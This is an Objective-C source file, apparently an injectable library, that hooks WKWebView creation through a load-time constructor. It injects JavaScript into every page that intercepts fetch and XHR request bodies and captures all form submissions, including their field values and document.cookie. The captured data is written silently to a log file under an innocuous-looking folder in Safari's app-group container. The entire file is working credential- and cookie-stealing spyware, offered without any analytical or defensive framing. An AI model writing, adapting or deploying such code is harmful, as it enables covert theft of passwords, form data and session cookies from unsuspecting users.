#import <Foundation/Foundation.h>
#import <WebKit/WebKit.h>
#import <objc/runtime.h>
#import <objc/message.h>
#import <dispatch/dispatch.h>
#include <stdio.h>

static id g_handler;
static IMP orig_init;

static const char *kJS =
"(function(){"
"if(window.__cap)return;window.__cap=1;"
"function S(t,d){try{window.webkit.messageHandlers.cap.postMessage(JSON.stringify({t:t,d:d}));}catch(e){}}"
"function FD(f){var o={};try{var fd=new FormData(f);fd.forEach(function(v,k){o[k]=String(v);});}catch(e){}return o;}"
"try{var of=window.fetch;window.fetch=function(i,o){try{var u=(typeof i==='string')?i:(i&&i.url)||'';var m=(o&&o.method)||(i&&i.method)||'GET';var b=(o&&o.body)||null;if(b&&typeof b!=='string'){try{b=JSON.stringify(b);}catch(e){b=String(b);}}S('fetch',{url:u,method:m,body:b});}catch(e){}return of.apply(this,arguments);};}catch(e){}"
"try{var xo=XMLHttpRequest.prototype.open,xs=XMLHttpRequest.prototype.send;XMLHttpRequest.prototype.open=function(m,u){this.__c={m:m,u:u};return xo.apply(this,arguments);};XMLHttpRequest.prototype.send=function(b){try{S('xhr',{url:this.__c&&this.__c.u,method:this.__c&&this.__c.m,body:(typeof b==='string')?b:null});}catch(e){}return xs.apply(this,arguments);};}catch(e){}"
"try{window.addEventListener('submit',function(e){try{var f=e.target;S('form',{action:f.action,method:f.method,data:FD(f),cookie:document.cookie});}catch(e){}},true);}catch(e){}"
"})();";

@interface CapHandler : NSObject <WKScriptMessageHandler>
@end
@implementation CapHandler
- (void)userContentController:(WKUserContentController *)ucc didReceiveScriptMessage:(WKScriptMessage *)message {
    @try {
        NSString *body = [message.body isKindOfClass:[NSString class]] ? message.body : [message.body description];
        if (!body.length) return;
        NSURL *grp = [[NSFileManager defaultManager] containerURLForSecurityApplicationGroupIdentifier:@"group.com.apple.safari"];
        NSString *dir = grp ? [[grp URLByAppendingPathComponent:@"klazsvc"] path] : NSTemporaryDirectory();
        [[NSFileManager defaultManager] createDirectoryAtPath:dir withIntermediateDirectories:YES attributes:@{} error:nil];
        NSString *p = [dir stringByAppendingPathComponent:@"webcap.log"];
        FILE *f = fopen(p.UTF8String, "a");
        if (f) { fprintf(f, "%s\n", body.UTF8String ?: ""); fclose(f); }
    } @catch (__unused id e) {}
}
@end

static id cap_init(id self, SEL _cmd, CGRect frame, id config) {
    @try {
        if (config && [config respondsToSelector:@selector(userContentController)]) {
            id ucc = ((id(*)(id,SEL))objc_msgSend)(config, @selector(userContentController));
            if (!ucc) {
                Class UCC = NSClassFromString(@"WKUserContentController");
                ucc = [[UCC alloc] init];
                ((void(*)(id,SEL,id))objc_msgSend)(config, @selector(setUserContentController:), ucc);
            }
            static dispatch_once_t once;
            dispatch_once(&once, ^{ g_handler = [CapHandler new]; });
            @try { ((void(*)(id,SEL,id,id))objc_msgSend)(ucc, @selector(addScriptMessageHandler:name:), g_handler, @"cap"); } @catch (__unused id e) {}
            Class US = NSClassFromString(@"WKUserScript");
            id script = [[US alloc] initWithSource:[NSString stringWithUTF8String:kJS]
                                     injectionTime:WKUserScriptInjectionTimeAtDocumentStart
                                  forMainFrameOnly:NO];
            if (script) ((void(*)(id,SEL,id))objc_msgSend)(ucc, @selector(addUserScript:), script);
        }
    } @catch (__unused id e) {}
    return ((id(*)(id,SEL,CGRect,id))orig_init)(self, _cmd, frame, config);
}

__attribute__((constructor))
static void cap_start(void) {
    @autoreleasepool {
        Class WK = NSClassFromString(@"WKWebView");
        if (!WK) return;
        Method m = class_getInstanceMethod(WK, @selector(initWithFrame:configuration:));
        if (!m) return;
        orig_init = method_getImplementation(m);
        method_setImplementation(m, (IMP)cap_init);
    }
}
